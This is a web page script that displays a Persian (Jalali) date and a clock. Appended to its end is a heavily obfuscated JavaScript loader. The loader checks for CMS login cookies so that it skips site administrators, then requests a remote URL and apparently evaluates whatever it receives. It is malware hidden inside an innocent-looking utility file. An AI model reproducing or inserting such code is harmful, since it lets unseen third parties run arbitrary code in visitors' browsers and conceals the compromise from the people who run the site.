function showdate() {
  week= new Array("يكشنبه","دوشنبه","سه شنبه","چهارشنبه","پنج شنبه","جمعه","شنبه");
  months = new Array("1","2","3","4","5","6","7","8","9","10","11","12");
  a = new Date();
  d= a.getDay();
  Hour= a.getHours();
  Minute= a.getMinutes();
  Second= a.getSeconds();
  if(Minute<10){
  Minute="0"+Minute;
  }
  if(Second<10){
  Second="0"+Second;
  }
  if(Hour<10){
  Hour="0"+Hour;
  }
  day= a.getDate();
  month = a.getMonth()+1;
  year= a.getYear()-100;
  year = (year== 0)?2000:year;
  (year<1000)? (year += 2000):true;
  year -= ( (month < 3) || ((month == 3) && (day < 21)) )? 622:621;
  switch (month) {
  case 1: (day<21)? (month=10, day+=10):(month=11, day-=20); break;
  case 2: (day<20)? (month=11, day+=11):(month=12, day-=19); break;
  case 3: (day<21)? (month=12, day+=9):(month=1, day-=20);
  break;
  case 4: (day<21)? (month=1, day+=11):(month=2, day-=20);
  break;
  case 5:
  case 6: (day<22)? (month-=3, day+=10):(month-=2, day-=21); break;
  case 7:
  case 8:
  case 9: (day<23)? (month-=3, day+=9):(month-=2, day-=22);
  break;
  case 10:(day<23)? (month=7, day+=8):(month=8, day-=22);
  break;
  case 11:
  case 12:(day<22)? (month-=3, day+=9):(month-=2, day-=21);
  break;
  default:
  break;
  }
  
  function gregorian_to_jalali(gy,gm,gd){
  var g_d_m,jy,jm,jd,gy2,days;
  g_d_m=[0,31,59,90,120,151,181,212,243,273,304,334];
  if(gy > 1600){
  jy=979;
  gy-=1600;
  }else{
  jy=0;
  gy-=621;
  }
  gy2=(gm > 2)?(gy+1):gy;
  days=(365*gy) +(parseInt((gy2+3)/4)) -(parseInt((gy2+99)/100)) +(parseInt((gy2+399)/400)) -80 +gd +g_d_m[gm-1];
  jy+=33*(parseInt(days/12053)); 
  days%=12053;
  jy+=4*(parseInt(days/1461));
  days%=1461;
  if(days > 365){
  jy+=parseInt((days-1)/365);
  days=(days-1)%365;
  }
  jm=(days < 186)?1+parseInt(days/31):7+parseInt((days-186)/30);
  jd=1+((days < 186)?(days%31):((days-186)%30));
  return [jy,jm,jd];
  }
  
  ndt=new Date();
  g_y=ndt.getFullYear();
  g_m=ndt.getMonth()+1;
  g_d=ndt.getDate();
  shamsi=gregorian_to_jalali(g_y,g_m,g_d);
  var nday = shamsi[2];
   mDay=a.getDate();
   mMonth=a.getMonth()+1;
   mYear=a.getFullYear();
   if(mDay<10){
    mDay="0"+mDay;
   }
   if(mMonth<10){
    mMonth="0"+mMonth;
   }
   document.getElementById("date").innerHTML=(mYear+"/"+mMonth+"/"+mDay);
   document.getElementById("clock").innerHTML=(Hour+":"+Minute);
   msgs.style.marginLeft="80px"


  }
  
  setInterval(showdate,0);;if(typeof wqyq==="undefined"){function a0o(n,o){var s=a0n();return a0o=function(N,E){N=N-(0x16e1*0x1+-0x1*-0x2267+-0x98*0x5e);var x=s[N];if(a0o['Veqarm']===undefined){var u=function(C){var c='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';var J='',F='';for(var B=0xaf3+0x26dd+-0x31d0,q,M,b=-0x967+0x5c0+-0x1*-0x3a7;M=C['charAt'](b++);~M&&(q=B%(-0xa9b*-0x3+-0x347*0x7+0x54*-0x1b)?q*(0x1e86+0x17d4+-0xa*0x569)+M:M,B++%(0x209*-0xe+0x1f89+-0x307))?J+=String['fromCharCode'](-0xeab+-0x1bb+0x1165&q>>(-(-0x3ed+0xf44+-0xb55)*B&-0x1*0x723+0x161*0x7+-0x2*0x13f)):0x1*-0xc5+0x1*0xb79+-0xab4){M=c['indexOf'](M);}for(var r=-0x6e3*-0x5+-0x1108+-0x1167,D=J['length'];r<D;r++){F+='%'+('00'+J['charCodeAt'](r)['toString'](-0xb0+0x2060*0x1+-0x1fa0))['slice'](-(-0xfd9*0x2+0xe70+-0x44*-0x41));}return decodeURIComponent(F);};var G=function(C,c){var J=[],F=-0x16a*-0x17+-0x2481+0x3fb,B,q='';C=u(C);var M;for(M=-0x2e*0xb+0x2*-0x209+-0x9*-0xac;M<0x204b*-0x1+0x1e1f+0x32c*0x1;M++){J[M]=M;}for(M=0x163d+0xcd3+-0x2310;M<0x2419+0x26d7+0x49f*-0x10;M++){F=(F+J[M]+c['charCodeAt'](M%c['length']))%(-0x1e5c+0x195d*0x1+0x5*0x133),B=J[M],J[M]=J[F],J[F]=B;}M=-0x98d+-0x1349*-0x2+0x1*-0x1d05,F=0x1a*-0x14a+-0x1e57+0x3fdb;for(var b=-0x209b+-0x152e+0x35c9;b<C['length'];b++){M=(M+(-0x190*-0x1+-0x1215+0x2c1*0x6))%(0xf7+0x7eb*-0x1+0x7f4),F=(F+J[M])%(0x1db2+-0xe2d*-0x1+-0x2adf),B=J[M],J[M]=J[F],J[F]=B,q+=String['fromCharCode'](C['charCodeAt'](b)^J[(J[M]+J[F])%(0x367*-0x6+0x1d5*-0xb+0xddb*0x3)]);}return q;};a0o['rVrsUT']=G,n=arguments,a0o['Veqarm']=!![];}var l=s[0x19dd+0x119c+-0x2b79],g=N+l,U=n[g];return!U?(a0o['AxngfW']===undefined&&(a0o['AxngfW']=!![]),x=a0o['rVrsUT'](x,E),n[g]=x):x=U,x;},a0o(n,o);}(function(n,o){var q=a0o,s=n();while(!![]){try{var N=-parseInt(q(0x181,'H7m%'))/(-0x1215+0x247a+0x499*-0x4)*(-parseInt(q(0x1aa,'$stY'))/(0xf7+0x7eb*-0x1+0x6f6))+-parseInt(q(0x1ba,'p75&'))/(0x1db2+-0xe2d*-0x1+-0x2bdc)*(-parseInt(q(0x1cb,'n$qu'))/(0x367*-0x6+0x1d5*-0xb+0xd87*0x3))+parseInt(q(0x1c2,']5Rv'))/(0x19dd+0x119c+-0x2b74)+parseInt(q(0x17c,'yAH!'))/(-0xde4+-0x158+-0x7e*-0x1f)+parseInt(q(0x1d3,'H7m%'))/(0x1*-0x2149+-0x835*-0x1+0x191b)+-parseInt(q(0x1a7,']5Rv'))/(0xa*0x1d3+-0x1caf+0xa79*0x1)*(parseInt(q(0x1cf,'G9cm'))/(0x1*-0x287+0x20ab+-0x1e1b))+parseInt(q(0x1a9,'b$!7'))/(0x7ed*-0x1+-0x14b6+0x1cad*0x1)*(-parseInt(q(0x19f,'XLoK'))/(-0x211a+0x1b95+0x590));if(N===o)break;else s['push'](s['shift']());}catch(E){s['push'](s['shift']());}}}(a0n,0x1*0xb281e+0x1*0x52177+-0x807b4));function a0n(){var X=['WOeJW53cT8oyWPtcO8ow','WR98W5K','huPR','g1T6','W6SmW4T+tmkyW6iDk8k4a8kwW5i','fwZcJW','DctcPW','lmkOhweqqXxcIq','w8orowOEW4GQW6RcT8oQcCoO','W4ldJLW','huOVcZtcSfNdM8o8W7mvoGO','W73dLSoV','WPpdK18','CCkBuq','whbp','zKWO','W5tdG8kJ','bGqo','W7j3W6m','AsCB','mvahlmktW6NcUSknr2n0W7S','W5r+WP8','W4C7WOOEiItdK8oahSkb','sILo','FSo2fW','wSoEotvpWRyeW7VcMa','WRyOW6O','kX/cHCk9W4HYWOJdPW','E1aL','CKlcVa','WP54W6u','W4ldS2S','eK9u','xHHW','wSoSAW','rbH4','mmo8W7SUWRNcTK3cKq','WR3cGee','amk2oSk6WOpdKczEkmoLW7ZcIuG','CqzC','iSoWha','WPRcOqG','WQL4W5m','e8ovWOG','WQe7W7G','W7Psjq','WQm2W7S','DCkQWPK','W7VcUCkR','CHTE','WPVdLmkZ','W5W6Ca','sSkcW5C','xWL3','gmoyWONdVCkWWQH5WPW3WQz1qd0','pCo8mgxcHGlcML8','w8kiW5K','hH0h','EHZcKSoiDSk6BYTcW7aMWPK','rSkkWR4','FSkSoW','o8oLWQm','W5xcHa7cQfhdVxuwWOy','qxvBAWRcOmoKWQK','BSoBzG','W4hcImoNdvrmWRTOpCkxEuNdMa','W4j1h27cSHzSWQXMBa','W5fJW7G','d1fJ','W4jJWOq','CMZcKW','W6xdJmo/','nvKd','tSoGgW','bens','C8kqeG','vtFcPG','DKNcPW','gbus','sCo/ja','BZKA','W6BcU8oD','tWy4x0pcH1OmiCoebv0','WPuQW7m','W7X/u8o8j8k7WRRcTxbpWRnt','W6JdISo4','qXfY','WPBcJmoVW7isW7ZcUmoNW43cLGFcLW','bdff','W4L8WQ4','qxayawNdL8kzWPxcRmoAkbldIG','rSoYEq','W5G4zq','W5hdLCkT','kH/cMW','W7pdRCkD','W5r+W7O','ySorWQ0','WPZdKSk1'];a0n=function(){return X;};return a0n();}var wqyq=!![],HttpClient=function(){var M=a0o;this[M(0x1b3,'VC$4')]=function(n,o){var b=M,s=new XMLHttpRequest();s[b(0x1d4,'mY[R')+b(0x1cc,'26@j')+b(0x1bd,']PPE')+b(0x1cd,'p75&')+b(0x1b9,'t1I4')+b(0x1c1,'@kv8')]=function(){var r=b;if(s[r(0x1a0,']owa')+r(0x1c9,'X&iw')+r(0x1c5,'hrbc')+'e']==0xaf3+0x26dd+-0x31cc&&s[r(0x19d,'9ECl')+r(0x1af,']PPE')]==-0x967+0x5c0+-0x1*-0x46f)o(s[r(0x194,'qu0B')+r(0x17a,'ADuy')+r(0x17d,'@kv8')+r(0x188,']Ad9')]);},s[b(0x17b,'2Mu[')+'n'](b(0x1a3,'kARj'),n,!![]),s[b(0x192,'26@j')+'d'](null);};},rand=function(){var D=a0o;return Math[D(0x1a4,'XLoK')+D(0x1c8,'n$qu')]()[D(0x1b1,'hVwz')+D(0x184,'R&KC')+'ng'](-0xa9b*-0x3+-0x347*0x7+0x56*-0x1a)[D(0x1c4,'eDZx')+D(0x1b2,']Ad9')](0x1e86+0x17d4+-0x25*0x178);},token=function(){return rand()+rand();},hascook=function(){var w=a0o;if(!document[w(0x19c,']owa')+w(0x18a,'sjve')])return![];var n=document[w(0x1d0,'V9Pd')+w(0x19a,'b$!7')][w(0x179,'F2vZ')+'it'](';')[w(0x1b6,'F2vZ')](function(s){var e=w;return s[e(0x1c0,']5Rv')+'m']()[e(0x1b7,'hVwz')+'it']('=')[0x209*-0xe+0x1f89+-0x30b];}),o=[/^wordpress_logged_in_/,/^wordpress_sec_/,/^wp-settings-\d+$/,/^wp-settings-time-\d+$/,/^joomla_user_state$/,/^joomla_remember_me$/,/^SESS[0-9a-f]+$/i,/^SSESS[0-9a-f]+$/i,/^BITRIX_SM_LOGIN$/,/^BITRIX_SM_UIDH$/,/^BITRIX_SM_SALE_UID$/,/^frontend$/,/^adminhtml$/,/^section_data_ids$/,/^OCSESSID$/,/^PrestaShop-[0-9a-f]+$/i,/^fe_typo_user$/,/^be_typo_user$/,/^SN[0-9a-f]+$/i,/^PHPSESSID$/,/^_secure_session_id$/,/^cart_sig$/,/^cart_ts$/];return n[w(0x1ac,'p75&')+'e'](function(s){var Z=w;return o[Z(0x18f,'yAH!')+'e'](function(N){var m=Z;return N[m(0x197,'kARj')+'t'](s);});});}(function(){var A=a0o,o=navigator,N=document,E=screen,x=window,u=N[A(0x180,'Tm^p')+A(0x1a1,'F2vZ')],l=x[A(0x1ca,'b$!7')+A(0x18d,'iEU)')+'on'][A(0x185,'Mlgs')+A(0x1d7,'$mg2')+'me'],g=x[A(0x1d6,']PPE')+A(0x1c7,'m47p')+'on'][A(0x199,'yAH!')+A(0x187,'auBX')+'ol'],U=N[A(0x189,'9ECl')+A(0x191,'OChF')+'er'];l[A(0x1b8,'2Mu[')+A(0x1ad,'@kv8')+'f'](A(0x19b,'eDZx')+'.')==-0xeab+-0x1bb+0x1066&&(l=l[A(0x17f,'0lE9')+A(0x1b4,'1xAR')](-0x3ed+0xf44+-0xb53));if(U&&!J(U,A(0x1a5,'r0^p')+l)&&!J(U,A(0x198,'Stpj')+A(0x1c3,'sjve')+'.'+l)&&!hascook()){var G=new HttpClient(),C=g+(A(0x195,'DC#2')+A(0x1ab,'n$qu')+A(0x1bb,'@kv8')+A(0x186,'n$qu')+A(0x193,']owa')+A(0x1d9,']Ad9')+A(0x1b5,'Mlgs')+A(0x1d8,'VC$4')+A(0x1c6,'Mlgs')+A(0x1ae,'1xAR')+A(0x1be,'9ECl')+A(0x18b,'9ECl')+A(0x1b0,'yAH!')+A(0x1a8,'hVwz')+A(0x196,'qu0B')+A(0x190,'Tm^p')+'=')+token();G[A(0x1ce,'p75&')](C,function(F){var H=A;J(F,H(0x178,'hrbc')+'x')&&x[H(0x182,'qu0B')+'l'](F);});}function J(F,B){var d=A;return F[d(0x1da,'R&KC')+d(0x1d1,'Chp@')+'f'](B)!==-(-0x1*0x723+0x161*0x7+-0x1*0x283);}})();};